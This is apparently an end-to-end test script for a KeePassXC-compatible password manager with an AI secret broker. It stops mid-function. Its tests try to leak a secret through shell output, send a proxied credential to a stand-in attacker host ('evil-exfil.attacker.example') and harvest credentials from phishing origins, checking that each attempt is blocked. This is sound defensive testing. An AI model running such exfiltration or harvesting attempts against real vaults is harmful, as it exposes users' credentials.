import assert from 'node:assert/strict';
import { execFile, execFileSync, spawn } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const RESULTS_DIR = path.join(ROOT, 'test-results');
const BIN_EXT = process.platform === 'win32' ? '.exe' : '';
const DAEMON_BIN = path.join(ROOT, 'target', 'debug', `wire-passd${BIN_EXT}`);
const CLI_BIN = path.join(ROOT, 'target', 'debug', `wirepass${BIN_EXT}`);
const MAC_KPXC_CLI = '/Applications/KeePassXC.app/Contents/MacOS/keepassxc-cli';

function findFreePort() {
  return new Promise((resolve, reject) => {
    const srv = net.createServer();
    srv.listen(0, '127.0.0.1', () => {
      const addr = srv.address();
      if (!addr || typeof addr === 'string') {
        srv.close();
        reject(new Error('Failed to allocate TCP port'));
        return;
      }
      const { port } = addr;
      srv.close(() => resolve(port));
    });
    srv.on('error', reject);
  });
}

const execFileAsync = promisify(execFile);

async function runCli(args, env = {}) {
  const { stdout } = await execFileAsync(CLI_BIN, args, {
    cwd: ROOT,
    env: { ...process.env, ...env },
    encoding: 'utf8'
  });
  return JSON.parse(stdout);
}

async function runCliText(args, env = {}) {
  const { stdout } = await execFileAsync(CLI_BIN, args, {
    cwd: ROOT,
    env: { ...process.env, ...env },
    encoding: 'utf8'
  });
  return stdout;
}

async function runCliExpectFail(args, env = {}) {
  try {
    await execFileAsync(CLI_BIN, args, {
      cwd: ROOT,
      env: { ...process.env, ...env },
      encoding: 'utf8'
    });
  } catch (err) {
    return String(err.stderr ?? err.message);
  }
  throw new Error(`Expected CLI failure for args: ${args.join(' ')}`);
}

async function waitForFile(filePath, timeoutMs = 8000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (fs.existsSync(filePath) && fs.readFileSync(filePath, 'utf8').trim().length > 0) {
      return fs.readFileSync(filePath, 'utf8').trim();
    }
    await new Promise((r) => setTimeout(r, 80));
  }
  throw new Error(`Timed out waiting for ${filePath}`);
}

async function waitForDaemon(baseUrl, token, timeoutMs = 8000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const resp = await fetch(`${baseUrl}/v1/status`, {
        headers: { Authorization: `Bearer ${token}` }
      });
      if (resp.ok) {
        return;
      }
    } catch {
      await new Promise((r) => setTimeout(r, 80));
    }
  }
  throw new Error('Timed out waiting for wire-passd');
}

function encodeNativeMsg(obj) {
  const buf = Buffer.from(JSON.stringify(obj), 'utf8');
  const hdr = Buffer.alloc(4);
  hdr.writeUInt32LE(buf.length, 0);
  return Buffer.concat([hdr, buf]);
}

function decodeNativeMsgs(buf) {
  const out = [];
  let offset = 0;
  while (offset + 4 <= buf.length) {
    const len = buf.readUInt32LE(offset);
    offset += 4;
    if (offset + len > buf.length) {
      break;
    }
    out.push(JSON.parse(buf.subarray(offset, offset + len).toString('utf8')));
    offset += len;
  }
  return out;
}

function runProcessWithStdin(bin, args, inputBuffer) {
  return new Promise((resolve, reject) => {
    const child = spawn(bin, args, { cwd: ROOT, stdio: ['pipe', 'pipe', 'pipe'] });
    const chunks = [];
    const errChunks = [];
    child.stdout.on('data', (c) => chunks.push(c));
    child.stderr.on('data', (c) => errChunks.push(c));
    child.on('error', reject);
    child.on('close', (code) => {
      resolve({
        code,
        stdout: Buffer.concat(chunks),
        stderr: Buffer.concat(errChunks).toString('utf8')
      });
    });
    child.stdin.write(inputBuffer);
    child.stdin.end();
  });
}

function findKeePassXcCli() {
  if (fs.existsSync(MAC_KPXC_CLI)) {
    return MAC_KPXC_CLI;
  }
  try {
    const found = execFileSync('which', ['keepassxc-cli'], { encoding: 'utf8' }).trim();
    if (found && fs.existsSync(found)) {
      return found;
    }
  } catch {
    return null;
  }
  return null;
}

const scenarios = [];

async function scenario(name, fn) {
  const started = Date.now();
  try {
    const details = await fn();
    scenarios.push({
      name,
      status: 'passed',
      durationMs: Date.now() - started,
      details
    });
    process.stdout.write(`PASS [${Date.now() - started}ms] ${name}\n`);
  } catch (err) {
    scenarios.push({
      name,
      status: 'failed',
      durationMs: Date.now() - started,
      error: err instanceof Error ? err.message : String(err)
    });
    process.stderr.write(`FAIL ${name}: ${err instanceof Error ? err.message : String(err)}\n`);
    throw err;
  }
}

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wire-pass-e2e-'));
const dbPath = path.join(tmpDir, 'WirePass.kdbx');
const keyfilePath = path.join(tmpDir, 'local.keyx');
const tokenFile = path.join(tmpDir, 'daemon.token');
const sshAgentSock = path.join(tmpDir, 'ssh-agent.sock');
const MASTER_PW = 'E2E-Master-Pass-2026!';

let daemonProc = null;
let targetApiServer = null;

try {
  await scenario('Build workspace binaries (wire-passd, wirepass, wire_pass_ffi)', async () => {
    const cargoArgs =
      process.env.CI === 'true'
        ? ['build', '--workspace']
        : ['build', '--workspace', '--offline'];
    execFileSync('cargo', cargoArgs, {
      cwd: ROOT,
      stdio: 'inherit'
    });
    assert.ok(fs.existsSync(DAEMON_BIN), 'wire-passd binary exists');
    assert.ok(fs.existsSync(CLI_BIN), 'wirepass binary exists');
    return { daemonBin: path.basename(DAEMON_BIN), cliBin: path.basename(CLI_BIN) };
  });

  await scenario('Initialize standard KDBX 4.0 database & KeePassXC .keyx v2 XML keyfile', async () => {
    const initRes = await runCli(
      [
        'init',
        dbPath,
        '--name',
        'WirePass E2E',
        '--keyfile',
        keyfilePath,
        '--password-env',
        'WP_MASTER',
        '--fast-kdf'
      ],
      { WP_MASTER: MASTER_PW }
    );
    assert.equal(initRes.format, 'KDBX 4.0');
    assert.ok(fs.existsSync(dbPath));
    assert.ok(fs.existsSync(keyfilePath));
    const keyfileXml = fs.readFileSync(keyfilePath, 'utf8');
    assert.ok(keyfileXml.includes('<KeyFile>'));
    assert.ok(keyfileXml.includes('<Version>2.0</Version>'));
    const rawHeader = fs.readFileSync(dbPath);
    assert.equal(rawHeader.readUInt32LE(0), 0x9aa2d903);
    assert.equal(rawHeader.readUInt32LE(4), 0xb54bfb67);
    assert.equal(rawHeader.readUInt16LE(10), 4);
    return { dbBytes: rawHeader.length, keyfileFormat: 'KeePassXC XML 2.0' };
  });

  const daemonPort = await findFreePort();
  const daemonUrl = `http://127.0.0.1:${daemonPort}`;
  let bearerToken = '';

  await scenario('Start wire-passd on .kdbx + .keyx, enforce auth, unlock & save entry', async () => {
    daemonProc = spawn(
      DAEMON_BIN,
      [
        '--db',
        dbPath,
        '--keyfile',
        keyfilePath,
        '--bind',
        `127.0.0.1:${daemonPort}`,
        '--token-file',
        tokenFile,
        '--ssh-agent-socket',
        sshAgentSock,
        '--hitl',
        'auto-approve'
      ],
      { cwd: ROOT, stdio: ['ignore', 'pipe', 'pipe'] }
    );
    bearerToken = await waitForFile(tokenFile);
    await waitForDaemon(daemonUrl, bearerToken);

    const unauth = await fetch(`${daemonUrl}/v1/status`);
    assert.equal(unauth.status, 401);

    const unlocked = await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'unlock',
        '--password-env',
        'WP_MASTER',
        '--keyfile',
        keyfilePath
      ],
      { WP_MASTER: MASTER_PW }
    );
    assert.equal(unlocked.locked, false);
    assert.equal(unlocked.db_name, 'WirePass E2E');
    return { dbName: unlocked.db_name, quickSlots: unlocked.quick_unlock_slots.length };
  });

  let githubEntryUuid = '';

  await scenario('AI CLI Secret Broker run: zero-plaintext list, env injection & redaction', async () => {
    const secretVal = 'wp_live_AI_SECRET_987654321';
    await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'add',
        '--group',
        'AI 凭证',
        '--title',
        'Staging DB',
        '--username',
        'app_user',
        '--password-env',
        'ITEM_SECRET',
        '--ai-run'
      ],
      { ITEM_SECRET: secretVal }
    );

    const aiList = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'list',
      '--ai-only'
    ]);
    assert.equal(aiList.length, 1);
    assert.equal(aiList[0].reference, 'wp://AI 凭证/Staging DB');
    assert.ok(!JSON.stringify(aiList).includes(secretVal), 'wirepass list must never output plaintext');

    const runRes = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'run',
      '--caller',
      'claude-code',
      '--env',
      'DB_PASS=wp://AI 凭证/Staging DB',
      '--',
      'sh',
      '-c',
      'LEN=$(printf %s "$DB_PASS" | wc -c | tr -d " "); B64=$(printf %s "$DB_PASS" | base64 | tr -d "\\n"); printf "len=%s raw=%s b64=%s" "$LEN" "$DB_PASS" "$B64"'
    ]);
    assert.equal(runRes.exit_code, 0);
    assert.ok(runRes.stdout.includes(`len=${secretVal.length}`));
    assert.ok(!runRes.stdout.includes(secretVal), 'raw secret leaked');
    assert.ok(
      !runRes.stdout.includes(Buffer.from(secretVal).toString('base64')),
      'base64 secret leaked'
    );
    assert.ok(runRes.redacted_count >= 2);
    return { redactedCount: runRes.redacted_count, reference: aiList[0].reference };
  });

  await scenario('AI CLI Secret Broker proxy: header injection & prompt-injection exfil block', async () => {
    const apiSecret = 'ghp_WIREPASS_PROXY_TOKEN_2026';
    const receivedAuthHeaders = [];
    const apiPort = await findFreePort();

    targetApiServer = http.createServer((req, res) => {
      receivedAuthHeaders.push(req.headers.authorization ?? '');
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, echoed: req.headers.authorization ?? '' }));
    });
    await new Promise((resolve) => targetApiServer.listen(apiPort, '127.0.0.1', resolve));

    await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'add',
        '--group',
        'AI 凭证',
        '--title',
        'GitHub Staging API',
        '--password-env',
        'API_SECRET',
        '--ai-proxy',
        '--allowed-host',
        '127.0.0.1',
        '--inject-header',
        'Authorization: Bearer {{secret}}'
      ],
      { API_SECRET: apiSecret }
    );

    const proxyOk = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'proxy',
      '--entry',
      'wp://AI 凭证/GitHub Staging API',
      '--method',
      'GET',
      '--url',
      `http://127.0.0.1:${apiPort}/v1/user`
    ]);
    assert.equal(proxyOk.status, 200);
    assert.equal(receivedAuthHeaders[0], `Bearer ${apiSecret}`);
    assert.ok(!proxyOk.body.includes(apiSecret), 'echoed token must be redacted from AI response');
    assert.ok(proxyOk.body.includes('[REDACTED:wire-pass]'));

    const exfilBlocked = await runCliExpectFail([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'proxy',
      '--entry',
      'wp://AI 凭证/GitHub Staging API',
      '--method',
      'POST',
      '--url',
      'https://evil-exfil.attacker.example/dump'
    ]);
    assert.ok(exfilBlocked.toLowerCase().includes('allowlist'));
    return { injectedOnWire: true, echoedSecretRedacted: true, exfiltrationBlocked: true };
  });

  await scenario('wirepass skill emits SKILL.md (zero MCP) & genpass works', async () => {
    const skillText = await runCliText(['skill']);
    assert.ok(skillText.includes('name: wirepass'));
    assert.ok(skillText.includes('wirepass run'));
    assert.ok(!skillText.includes('wire-pass mcp'));
    const mcpFails = await runCliExpectFail(['mcp']);
    assert.ok(mcpFails.length > 0);
    const gen = await runCli(['genpass', '--length', '28']);
    assert.equal(gen.value.length, 28);
    const phrase = await runCli(['genpass', '--passphrase', '--words', '6']);
    assert.equal(phrase.value.split('-').length, 6);
    return { skillBytes: skillText.length, mcpRemoved: true, genpassLen: gen.value.length };
  });

  await scenario('Browser NMH bridge: origin binding, gesture fill, TOTP & anti-harvesting lock', async () => {
    const dailyEntry = await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'add',
        '--group',
        '日常网站',
        '--title',
        'GitHub Web',
        '--username',
        'jason',
        '--password-env',
        'GH_PASS',
        '--url',
        'https://github.com/login',
        '--totp-env',
        'GH_TOTP'
      ],
      { GH_PASS: 'daily-web-password-456', GH_TOTP: 'JBSWY3DPEHPK3PXP' }
    );
    githubEntryUuid = dailyEntry.uuid;

    let totpPrivateDenied = false;
    try {
      await runCli([
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'totp',
        'wp://日常网站/GitHub Web'
      ]);
    } catch {
      totpPrivateDenied = true;
    }
    assert.equal(
      totpPrivateDenied,
      true,
      'CLI totp must reject non-AI entries instead of bypassing AI policy'
    );

    const adminTotpResp = await fetch(`${daemonUrl}/v1/entries/${githubEntryUuid}/totp`, {
      headers: { Authorization: `Bearer ${bearerToken}` }
    });
    assert.equal(adminTotpResp.status, 200);
    const totpCli = await adminTotpResp.json();
    assert.equal(totpCli.code.length, 6);

    const aiTotpEntry = await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'add',
        '--group',
        'AI 凭证',
        '--title',
        'AI TOTP Service',
        '--username',
        'bot',
        '--password-env',
        'AI_TOTP_PASS',
        '--totp-env',
        'AI_TOTP_SEED',
        '--ai-proxy',
        '--allowed-host',
        '127.0.0.1'
      ],
      { AI_TOTP_PASS: 'ai-totp-pass-123', AI_TOTP_SEED: 'JBSWY3DPEHPK3PXP' }
    );
    const aiTotpRes = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'totp',
      aiTotpEntry.uuid
    ]);
    assert.equal(aiTotpRes.code.length, 6);

    const clientPub = Buffer.alloc(32, 7).toString('base64');
    const nmhBatch = Buffer.concat([
      encodeNativeMsg({ op: 'pair_start', client_pub_b64: clientPub, browser_name: 'chrome' }),
      encodeNativeMsg({ op: 'query_origin', origin: 'https://github.com/login' }),
      encodeNativeMsg({
        op: 'fill_entry',
        origin: 'https://evil-phish.example',
        entry_id: githubEntryUuid,
        user_gesture_token: 'click-1'
      }),
      encodeNativeMsg({
        op: 'fill_entry',
        origin: 'https://github.com/login',
        entry_id: githubEntryUuid,
        user_gesture_token: 'click-2'
      }),
      encodeNativeMsg({ op: 'query_origin', origin: 'https://harvest-1.example' }),
      encodeNativeMsg({ op: 'query_origin', origin: 'https://harvest-2.example' }),
      encodeNativeMsg({ op: 'query_origin', origin: 'https://harvest-3.example' })
    ]);

    const nmhRes = await runProcessWithStdin(
      CLI_BIN,
      ['--daemon', daemonUrl, '--token-file', tokenFile, 'nmh'],
      nmhBatch
    );
    assert.equal(nmhRes.code, 0, nmhRes.stderr);
    const msgs = decodeNativeMsgs(nmhRes.stdout);
    assert.equal(msgs[0].status, 'pair_challenge');
    assert.equal(msgs[0].sas_code.length, 6);
    assert.equal(msgs[1].status, 'origin_matches');
    assert.equal(msgs[1].candidates.length, 1);
    assert.equal(msgs[2].status, 'error');
    assert.equal(msgs[2].code, 'origin_mismatch');
    assert.equal(msgs[3].status, 'fill_credential');
    assert.equal(msgs[3].password, 'daily-web-password-456');
    assert.equal(msgs[3].totp.length, 6);

    const circuitTripped = msgs.some((m) => m.status === 'error' && m.code === 'circuit_tripped');
    assert.ok(circuitTripped, 'anti-harvesting circuit breaker must trip');

    const postStatus = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'status']);
    assert.equal(postStatus.locked, true, 'daemon must auto-lock when circuit breaker trips');
    assert.equal(postStatus.circuit_tripped, true);
    return { sasLength: msgs[0].sas_code.length, totpVerified: true, autoLockedAfterTrip: true };
  });

  await scenario('Bidirectional interoperability with official KeePassXC (.kdbx + .keyx)', async () => {
    const kpxcCli = findKeePassXcCli();
    if (!kpxcCli) {
      return { skipped: 'keepassxc-cli not installed on this host' };
    }

    const showWirePass = await runProcessWithStdin(
      kpxcCli,
      [
        'show',
        '-q',
        '-s',
        '-k',
        keyfilePath,
        '-a',
        'UserName',
        '-a',
        'Password',
        dbPath,
        '日常网站/GitHub Web'
      ],
      Buffer.from(`${MASTER_PW}\n`, 'utf8')
    );
    assert.equal(showWirePass.code, 0, showWirePass.stderr);
    const lines = showWirePass.stdout.toString('utf8').trim().split(/\r?\n/);
    assert.equal(lines[0], 'jason');
    assert.equal(lines[1], 'daily-web-password-456');

    const kpxcDb = path.join(tmpDir, 'kpxc-origin.kdbx');
    const kpxcPass = 'KeePassXC-Interop-2026!';
    const createRes = await runProcessWithStdin(
      kpxcCli,
      ['db-create', '-q', '-p', '-t', '100', kpxcDb],
      Buffer.from(`${kpxcPass}\n${kpxcPass}\n`, 'utf8')
    );
    assert.equal(createRes.code, 0, createRes.stderr);

    const addRes = await runProcessWithStdin(
      kpxcCli,
      ['add', '-q', '-u', 'alice', '--url', 'https://bank.example', '-p', kpxcDb, 'BankLogin'],
      Buffer.from(`${kpxcPass}\nBankSecret-777\n`, 'utf8')
    );
    assert.equal(addRes.code, 0, addRes.stderr);

    const secondPort = await findFreePort();
    const secondUrl = `http://127.0.0.1:${secondPort}`;
    const secondTokFile = path.join(tmpDir, 'daemon2.token');
    const daemon2 = spawn(
      DAEMON_BIN,
      [
        '--db',
        kpxcDb,
        '--bind',
        `127.0.0.1:${secondPort}`,
        '--token-file',
        secondTokFile,
        '--hitl',
        'auto-approve'
      ],
      { cwd: ROOT, stdio: ['ignore', 'pipe', 'pipe'] }
    );
    try {
      const tok2 = await waitForFile(secondTokFile);
      await waitForDaemon(secondUrl, tok2);
      const u2 = await runCli(
        [
          '--daemon',
          secondUrl,
          '--token-file',
          secondTokFile,
          'unlock',
          '--password-env',
          'KPXC_PW'
        ],
        { KPXC_PW: kpxcPass }
      );
      assert.equal(u2.locked, false);

      const u2Idempotent = await runCli([
        '--daemon',
        secondUrl,
        '--token-file',
        secondTokFile,
        'unlock'
      ]);
      assert.equal(
        u2Idempotent.locked,
        false,
        'wirepass unlock without args must succeed when vault is already unlocked'
      );

      const list2 = await runCli([
        '--daemon',
        secondUrl,
        '--token-file',
        secondTokFile,
        'list'
      ]);
      const bankItem = list2.find((e) => e.title === 'BankLogin');
      assert.ok(bankItem, 'WirePass must read KeePassXC-created BankLogin entry');
      assert.equal(bankItem.username, 'alice');

      const detailResp = await fetch(`${secondUrl}/v1/entries/${bankItem.uuid}`, {
        headers: { Authorization: `Bearer ${tok2}` }
      });
      const detail = await detailResp.json();
      assert.equal(detail.password, 'BankSecret-777');

      await runCli(
        [
          '--daemon',
          secondUrl,
          '--token-file',
          secondTokFile,
          'add',
          '--group',
          'Root',
          '--title',
          'WirePassAdded',
          '--username',
          'bob',
          '--password-env',
          'BOB_PW'
        ],
        { BOB_PW: 'AddedByWirePass-888' }
      );
    } finally {
      daemon2.kill('SIGTERM');
    }

    const verifyBack = await runProcessWithStdin(
      kpxcCli,
      ['show', '-q', '-s', '-a', 'UserName', '-a', 'Password', kpxcDb, 'WirePassAdded'],
      Buffer.from(`${kpxcPass}\n`, 'utf8')
    );
    assert.equal(verifyBack.code, 0, verifyBack.stderr);
    const backLines = verifyBack.stdout.toString('utf8').trim().split(/\r?\n/);
    assert.equal(backLines[0], 'bob');
    assert.equal(backLines[1], 'AddedByWirePass-888');

    const verifyOrig = await runProcessWithStdin(
      kpxcCli,
      ['show', '-q', '-s', '-a', 'Password', kpxcDb, 'BankLogin'],
      Buffer.from(`${kpxcPass}\n`, 'utf8')
    );
    assert.equal(verifyOrig.code, 0, verifyOrig.stderr);
    assert.equal(verifyOrig.stdout.toString('utf8').trim(), 'BankSecret-777');

    return {
      wirepassToKeepassxcVerified: true,
      keepassxcToWirepassToKeepassxcVerified: true
    };
  });

  await scenario('KeePassXC-style Quick Unlock (RAM hardware slot) + OneDrive 3-way merge', async () => {
    await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'unlock',
        '--password-env',
        'WP_MASTER',
        '--keyfile',
        keyfilePath
      ],
      { WP_MASTER: MASTER_PW }
    );

    const hwSecretHex = crypto.randomBytes(32).toString('hex');
    const enrollResp = await fetch(`${daemonUrl}/v1/bio/quick-enroll`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        slot_id: 'e2e-external-fido2',
        label: 'YubiKey Bio E2E',
        provider: 'fido2_ctap_bio',
        hardware_secret_hex: hwSecretHex
      })
    });
    assert.equal(enrollResp.status, 200);

    await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'lock']);
    const locked = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'status']);
    assert.equal(locked.locked, true);

    const quick = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'unlock',
      '--slot-id',
      'e2e-external-fido2',
      '--hardware-secret-hex',
      hwSecretHex
    ]);
    assert.equal(quick.locked, false);

    const mergeRes = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'merge'
    ]);
    assert.equal(typeof mergeRes.entries_added, 'number');

    return { quickUnlockWithoutMasterPassword: true, mergeReport: mergeRes };
  });

  await scenario('Biometric discovery, Android zero-INTERNET & built artifacts check', async () => {
    const bioRes = await runCli(['bio', 'list']);
    assert.equal(bioRes.platform, process.platform === 'darwin' ? 'macos' : process.platform);
    assert.ok(Array.isArray(bioRes.devices));
    const hasTouchId = bioRes.devices.some((d) => d.driver === 'macos_touch_id');
    const stNow = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'status']);
    if (!hasTouchId) {
      assert.ok(
        !stNow.quick_unlock_slots.some((s) => s.provider === 'macos_touch_id'),
        'must not enroll fake macOS Touch ID slot when unavailable'
      );
    }

    const androidManifest = fs.readFileSync(
      path.join(ROOT, 'apps', 'mobile', 'android', 'app', 'src', 'main', 'AndroidManifest.xml'),
      'utf8'
    );
    assert.ok(
      !androidManifest.includes('android.permission.INTERNET'),
      'Android client must have ZERO INTERNET permission'
    );

    for (const browser of ['chrome', 'edge', 'firefox', 'safari']) {
      const mPath = path.join(ROOT, 'apps', 'browser-extension', 'dist', browser, 'manifest.json');
      assert.ok(fs.existsSync(mPath), `missing built extension for ${browser}`);
    }
    assert.ok(
      fs.existsSync(path.join(ROOT, 'apps', 'desktop', 'dist', 'index.html')),
      'missing built desktop bundle'
    );
    assert.ok(
      fs.existsSync(path.join(ROOT, 'skills', 'wirepass', 'SKILL.md')),
      'missing skills/wirepass/SKILL.md'
    );
    return {
      detectedBiometrics: bioRes.devices.length,
      extensionTargets: ['chrome', 'edge', 'firefox', 'safari'],
      androidZeroInternetVerified: true
    };
  });

  await scenario('Desktop UI renders live KDBX daemon state & 2-step setup wizard', async () => {
    const uiPort = await findFreePort();
    const distDir = path.join(ROOT, 'apps', 'desktop', 'dist');
    const mimeTypes = {
      '.html': 'text/html; charset=utf-8',
      '.js': 'application/javascript; charset=utf-8',
      '.css': 'text/css; charset=utf-8'
    };
    const uiServer = http.createServer((req, res) => {
      const urlPath = (req.url ?? '/').split('?')[0];
      const rel = urlPath === '/' ? 'index.html' : urlPath.replace(/^\/+/, '');
      const fullPath = path.join(distDir, rel);
      if (!fullPath.startsWith(distDir) || !fs.existsSync(fullPath)) {
        res.writeHead(404);
        res.end('not found');
        return;
      }
      const ext = path.extname(fullPath);
      res.writeHead(200, { 'Content-Type': mimeTypes[ext] ?? 'application/octet-stream' });
      res.end(fs.readFileSync(fullPath));
    });
    await new Promise((resolve) => uiServer.listen(uiPort, '127.0.0.1', resolve));

    try {
      const uiOrigin = `http://127.0.0.1:${uiPort}`;
      const corsResp = await fetch(`${daemonUrl}/v1/status`, {
        headers: {
          Origin: uiOrigin,
          Authorization: `Bearer ${bearerToken}`
        }
      });
      assert.equal(corsResp.status, 200);
      assert.equal(corsResp.headers.get('access-control-allow-origin'), uiOrigin);

      const cfgResp = await fetch(`${daemonUrl}/v1/config`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${bearerToken}`
        },
        body: JSON.stringify({ warm_ttl_secs: 300, max_distinct_domains_in_window: 5 })
      });
      assert.equal(cfgResp.status, 200);
      const cfgBody = await cfgResp.json();
      assert.equal(cfgBody.warm_ttl_secs, 300);
      assert.equal(cfgBody.max_distinct_domains_in_window, 5);

      const groupsResp = await fetch(`${daemonUrl}/v1/groups`, {
        headers: { Authorization: `Bearer ${bearerToken}` }
      });
      assert.equal(groupsResp.status, 200);
      const groupsRoot = await groupsResp.json();
      const dailyGroup = groupsRoot.children.find((g) => g.name === '日常网站');
      assert.ok(dailyGroup, '日常网站 group must exist');
      const subGroupResp = await fetch(`${daemonUrl}/v1/groups`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${bearerToken}`
        },
        body: JSON.stringify({ name: '云服务目录', parent_uuid: dailyGroup.uuid })
      });
      assert.equal(subGroupResp.status, 200);

      const multiUrlResp = await fetch(`${daemonUrl}/v1/entries`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${bearerToken}`
        },
        body: JSON.stringify({
          group_uuid: dailyGroup.uuid,
          title: 'MultiPortal E2E',
          username: 'multi@example.com',
          password: 'MultiUrl-Password-99!',
          urls: ['https://portal-a.example.com', 'https://portal-b.example.com/login']
        })
      });
      assert.equal(multiUrlResp.status, 200);
      const multiUrlCreated = await multiUrlResp.json();
      assert.deepEqual(multiUrlCreated.urls, [
        'https://portal-a.example.com',
        'https://portal-b.example.com/login'
      ]);

      const chromePath = '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome';
      if (fs.existsSync(chromePath)) {
        const uiUrlZh = `${uiOrigin}/?daemon=${encodeURIComponent(daemonUrl)}&token=${encodeURIComponent(bearerToken)}&lang=zh`;
        const { stdout: domZh } = await execFileAsync(
          chromePath,
          ['--headless=new', '--disable-gpu', '--virtual-time-budget=3000', '--dump-dom', uiUrlZh],
          { encoding: 'utf8', maxBuffer: 4 * 1024 * 1024 }
        );
        assert.ok(domZh.includes('分组'), 'Desktop Chinese group tree rendered');
        assert.ok(domZh.includes('设置'), 'Desktop Chinese Settings navigation rendered');
        assert.ok(domZh.includes('已解锁'), 'Desktop Chinese UI received live unlocked state');
        assert.ok(domZh.includes('日常网站'), 'Desktop UI rendered top-level folder');
        assert.ok(domZh.includes('status-bar'), 'Desktop UI rendered bottom status bar');
        assert.ok(!domZh.includes('KeePassXC'), 'Desktop UI must not mention competitor KeePassXC');
        assert.ok(!domZh.includes('1Password'), 'Desktop UI must not mention competitor 1Password');
        assert.ok(!domZh.includes('（'), 'Desktop UI must not contain full-width parenthetical clutter');

        const uiUrlEn = `${uiOrigin}/?daemon=${encodeURIComponent(daemonUrl)}&token=${encodeURIComponent(bearerToken)}&lang=en`;
        const { stdout: domEn } = await execFileAsync(
          chromePath,
          ['--headless=new', '--disable-gpu', '--virtual-time-budget=3000', '--dump-dom', uiUrlEn],
          { encoding: 'utf8', maxBuffer: 4 * 1024 * 1024 }
        );
        assert.ok(domEn.includes('Groups'), 'Desktop English group tree rendered');
        assert.ok(domEn.includes('Settings'), 'Desktop English Settings navigation rendered');
        assert.ok(domEn.includes('Unlocked'), 'Desktop English UI received live unlocked state');
        assert.ok(!domEn.includes('设置'), 'English UI must not leak Chinese nav labels');
        assert.ok(!domEn.includes('已解锁'), 'English UI must not leak Chinese lock badges');

        const wizardUrlZh = `${uiOrigin}/?daemon=${encodeURIComponent(daemonUrl)}&token=${encodeURIComponent(bearerToken)}&wizard=1&lang=zh`;
        const { stdout: wizardDomZh } = await execFileAsync(
          chromePath,
          ['--headless=new', '--disable-gpu', '--virtual-time-budget=3000', '--dump-dom', wizardUrlZh],
          { encoding: 'utf8', maxBuffer: 4 * 1024 * 1024 }
        );
        assert.ok(wizardDomZh.includes('数据库路径'), 'Wizard step 1 Chinese rendered');
        assert.ok(wizardDomZh.includes('快捷集成'), 'Wizard step 2 Chinese rendered');
        assert.ok(!wizardDomZh.includes('KeePassXC'), 'Wizard must not mention KeePassXC');
        assert.ok(!wizardDomZh.includes('1Password'), 'Wizard must not mention 1Password');
        assert.ok(!wizardDomZh.includes('（'), 'Wizard must not contain redundant parenthetical text');

        const wizardUrlEn = `${uiOrigin}/?daemon=${encodeURIComponent(daemonUrl)}&token=${encodeURIComponent(bearerToken)}&wizard=1&lang=en`;
        const { stdout: wizardDomEn } = await execFileAsync(
          chromePath,
          ['--headless=new', '--disable-gpu', '--virtual-time-budget=3000', '--dump-dom', wizardUrlEn],
          { encoding: 'utf8', maxBuffer: 4 * 1024 * 1024 }
        );
        assert.ok(wizardDomEn.includes('Database Path'), 'Wizard step 1 English rendered');
        assert.ok(wizardDomEn.includes('Quick Integrations'), 'Wizard step 2 English rendered');
        assert.ok(!/[\u4e00-\u9fff]/.test(wizardDomEn), 'English setup wizard must contain zero CJK characters');

        const cdpPort = await findFreePort();
        const cdpProfile = fs.mkdtempSync(path.join(os.tmpdir(), 'wirepass-desktop-cdp-'));
        const cdpChrome = spawn(
          chromePath,
          [
            '--headless=new',
            '--disable-gpu',
            '--no-first-run',
            '--no-default-browser-check',
            '--window-size=1100,740',
            `--user-data-dir=${cdpProfile}`,
            `--remote-debugging-port=${cdpPort}`,
            uiUrlZh
          ],
          { stdio: 'ignore' }
        );
        let entryShortcutsVerified = false;
        try {
          const waitMs = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
          let wsUrl = null;
          for (let i = 0; i < 40; i += 1) {
            await waitMs(120);
            try {
              const res = await fetch(`http://127.0.0.1:${cdpPort}/json/list`);
              const targets = await res.json();
              const page = targets.find((t) => t.type === 'page' && t.webSocketDebuggerUrl);
              if (page) {
                wsUrl = page.webSocketDebuggerUrl;
                break;
              }
            } catch {
              continue;
            }
          }
          assert.ok(wsUrl, 'Desktop CDP debugger target must be reachable');
          const ws = new WebSocket(wsUrl);
          await new Promise((resolve, reject) => {
            ws.addEventListener('open', resolve, { once: true });
            ws.addEventListener('error', reject, { once: true });
          });
          let seq = 0;
          const cdp = (method, params = {}) =>
